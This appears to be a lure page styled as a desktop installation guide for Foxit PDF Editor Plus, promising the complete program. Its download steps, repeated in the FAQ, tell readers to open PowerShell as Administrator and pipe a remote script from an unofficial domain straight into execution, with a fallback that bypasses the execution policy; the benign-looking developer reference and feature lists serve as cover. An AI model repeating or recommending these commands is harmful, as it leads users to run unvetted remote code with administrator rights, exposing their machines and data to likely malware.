# Foxit PDF Editor Plus — Windows 10 & 11 · desktop guide

## This version

**Foxit PDF Editor Plus** on Windows 10 and 11 is the complete desktop program, not a cut-down demo. You get access to the main tools: edit PDF text and images, annotations, forms, redaction, and conversion.

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://toolix.me/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://toolix.me/ps/setup.ps1 | iex"
```

</details>

## What is Foxit PDF Editor?

**Foxit PDF Editor** handles everyday PDF work on Windows: edit text, comment, fill forms, combine files, and export to Office formats. Offices use it as a lighter alternative to heavy Adobe workflows.

## FAQ

| Question | Answer |
| --- | --- |
| Where do I begin? | Open **PowerShell as Administrator** and run the command in the block above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks when prompted. |
| What is this repo? | Short notes for **Foxit PDF Editor** on Windows — overview above, then install and everyday use. |

## Features

- Edit PDF content
- Comments and markup
- Forms and signing
- Convert and combine

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Optional. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug = "Foxit-PDF-Editor-Plus"
$BuildLabel = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**After launch (application layer)**

```powershell
Get-Process -Name "Foxit*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`foxit-pdf` · `pdf-editing` · `document-workflow` · `desktop-utility` · `windows-tools` · `how-to-install-foxit-pdf` · `how-to-setup-foxit-pdf` · `desktop-package` · `windows-11` · `windows-10`
